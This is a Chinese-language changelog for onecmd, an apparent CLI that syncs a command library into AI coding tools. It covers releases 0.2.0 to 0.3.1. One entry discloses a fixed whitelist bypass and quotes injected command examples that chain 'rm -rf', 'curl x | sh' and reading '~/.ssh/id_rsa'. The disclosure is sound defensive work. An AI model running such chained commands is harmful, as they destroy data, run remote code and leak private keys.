# 变更日志

本文件记录 onecmd 的所有用户可见变更。格式参考 [Keep a Changelog](https://keepachangelog.com/zh-CN/1.1.0/)，版本号遵循 [语义化版本](https://semver.org/lang/zh-CN/)。在 0.x 阶段，破坏性变更会提升次版本号并在下方明确说明。

## [0.3.1] - 2026-12-23

### Fixed

- 修复 `tests/sync.test.mjs` 中 `targetDir` / `stateFilePath` 断言硬编码 POSIX 路径导致 Windows CI 失败的问题；测试改用 `path.join` / `resolve`，跨平台一致。
- CI 的 macOS 作业改用 `macos-15` runner 标签：`macos-latest` 作业长时间停留在 queued 状态，`macos-15` 可正常调度并通过测试。
- 补充首次发布引导说明：npm 目前不支持为尚不存在的包配置 Trusted Publisher，`0.3.1` 是建议通过 `RELEASING.md` 手动引导首次发布的版本；`0.3.0` 准备期间因上述 Windows 测试问题未发布到 npm，标签保留作历史记录。

## [0.3.0] - 2026-12-23

这是项目定位为「模板优先的个人命令库」后的第一个版本，重点是把安全边界、开源治理与发布流程补齐。

### Added

- 新增 `onecmd search <关键词...>`：按名称、标题、描述、标签搜索命令，支持 `--group / --category / --profile / --json`。
- 新增 `onecmd uninstall`：按状态文件删除 onecmd 生成的受管文件；默认保留被本地修改过的文件，支持 `--target`、`--dry-run`、`--force`，并清理空的分类子目录。
- 新增 `onecmd doctor`：只读检查 Node 版本、`onecmd.toml`、命令库 lint、`docs/catalog.md` 一致性、状态文件与受管文件状态。
- 新增 `onecmd new <name>`：按小类、标题、描述生成符合规范的命令骨架，自动带上小类护栏关键词；支持 `--dry-run`。
- CLI 支持 `--root <dir>`（以及环境变量 `ONECMD_ROOT`）指向任意命令库；`onecmd lint` 同样支持 `--root`。
- 新增社区健康文件：`CONTRIBUTING.md`、`CODE_OF_CONDUCT.md`、`SECURITY.md`、`MAINTAINERS.md`、`RELEASING.md`、issue 模板、PR 模板与 Dependabot 配置。
- 新增英文文档 `README.en.md`，中英文 README 顶部互相链接。
- 新增 `npm run test:pack` 与环境 `scripts/smoke-pack.mjs`：`npm pack` → 检查 tarball 文件清单 → 安装到临时前缀 → 验证 `--version`、`list --json`、`lint --check-index` 可用。
- 新增 `npm run release:check` 与 `scripts/check-release.mjs`：校验 git 标签、`package.json`、`package-lock.json`、`CHANGELOG.md` 版本一致。
- 新增 `.github/workflows/release.yml`：完成首次发布引导并设置仓库变量 `NPM_PUBLISH_ENABLED=true` 后，推送 `v*` 标签时通过 npm Trusted Publishing（OIDC）带 provenance 发布；`RELEASING.md` 记录了 npm 尚不支持 OIDC 首发时的手动引导步骤。
- 新增 `tests/lint.test.mjs`（lint 规则单测）、`tests/context.test.mjs`（`context` 白名单与注入用例）、`tests/golden.test.mjs`（五个目标编译输出 golden 快照）、`tests/uninstall.test.mjs`、`tests/doctor.test.mjs`、`tests/new.test.mjs`、`tests/project.test.mjs`（版本、README 计数、社区文件与配置一致性）。
- 新增 `docs/examples.md` 与 `examples/`，给出个人裁剪配置与自定义示例；示例配置已纳入 npm 包文件清单。
- 新增静态文档站生成器 `scripts/site.mjs` 与 GitHub Pages 工作流（可选启用）。

### Changed

- 项目定位改为「模板优先」：README 顶部先给出 `Use this template` / fork 的定制路径，其次才是直接安装 CLI。
- `package.json` 补齐 `repository`、`homepage`、`bugs`、`keywords`、`author`、`publishConfig` 等开源元数据；版本号唯一来源为 `package.json`，移除 `onecmd.toml` 中重复的 `repo.version`。
- Node 最低版本提升至 **22**（Node 20 已结束生命周期）；CI 覆盖 Node 22 / 24 / 26，并增加 Windows 与 macOS 作业。
- CI 中的 GitHub Actions 全部固定到完整 commit SHA，由 Dependabot 每周跟进更新。
- `scripts/lint.mjs` 的规则抽取到 `src/lint.mjs`，便于独立单测；目录检查与命令行入口保留在脚本中。
- README 增加卸载/回滚、安全模型、`doctor`、`new`、`search`、发布流程与贡献入口的说明。
- `context` 示例命令 `git tag --sort=-creatordate | head -5` 改为无管道的 `git tag --sort=-creatordate`，以符合收紧后的白名单。
- 打包文件清单包含 `docs/`、`CHANGELOG.md`、`README.en.md`，使安装后的 `lint --check-index` 也可用。
- 三条 README 维护提示：计数由测试校验、版本由发布脚本校验、目录由 lint 校验。

### Fixed

- **安全：修复 `context` 只读白名单可被绕过的问题。** 原先仅做前缀匹配，`git diff --staged; rm -rf ~/x`、`git log --format=%H && curl x | sh`、`ls; cat ~/.ssh/id_rsa` 等都能通过 lint 并在 Claude Code 目标中被自动执行。现在改为字符白名单 + 子命令参数白名单，拒绝命令连接符、管道、重定向、命令替换、引号、通配符、`~` 展开，并限制 `git diff/show/log` 等子命令为已知只读参数；编译渲染时再校验一次，绕过 lint 直接编译也会失败。
- `onecmd sync` 在状态文件损坏时除按空状态处理外，会向 stderr 输出明确警告，说明文件位置与原因。
- `onecmd uninstall` 拒绝清理损坏的状态文件，并要求人工确认，避免误删或遗漏。

### Security

- 详见 [SECURITY.md](SECURITY.md) 的威胁模型：`context` 自动执行面、恶意命令内容审查、同步写入边界与发布供应链。
- 发布供应链：运行时零依赖；开发依赖固定精确版本并有 lockfile；Actions 固定 SHA；npm 发布使用 Trusted Publishing 与 provenance。

## [0.2.0] - 2026-12-23

### Added

- 288 条命令、12 个群组、40 个小类，覆盖研发、办公、商业与营销、学习、投资、电脑、生活、法务与财务、内容与设计、文件产出、人物与框架、元与思维。
- `onecmd` CLI：`sync` / `list` / `show` / `lint`，支持同步到 Claude Code、Codex CLI、Cursor、GitHub Copilot、Gemini CLI 五种目标。
- `sync` 支持 profile、群组、小类、目标筛选，`--dry-run`、`--check`、`--prune`、`--force`、`--dest` 与 `--home` / `--cwd` 覆盖。
- 命令文件规范（`docs/spec.md`）、群组与小类治理（`docs/taxonomy.md`）、自动生成的完整目录（`docs/catalog.md`）与 JSON Schema（`schema/command.schema.json`）。
- 护栏关键词强制检查、正文五段结构、参数与占位符一致性、危险模式、目录漂移等 lint 规则。
- 35 个同步引擎、编译与 CLI 测试。
- Prettier、EditorConfig 与 `.gitattributes` 统一格式与换行；GitHub Actions CI 运行 `npm run check`。

### Changed

- 命名、描述与护栏措辞在多轮修整中对齐；`args` 声明与正文占位符统一校验。

### Fixed

- 修正各命令的输入与输出措辞，使其与 declared args 实际接线一致。

[0.3.1]: https://github.com/ai-magpie/onecmd/releases/tag/v0.3.1
[0.3.0]: https://github.com/ai-magpie/onecmd/releases/tag/v0.3.0
[0.2.0]: https://github.com/ai-magpie/onecmd/releases/tag/v0.2.0
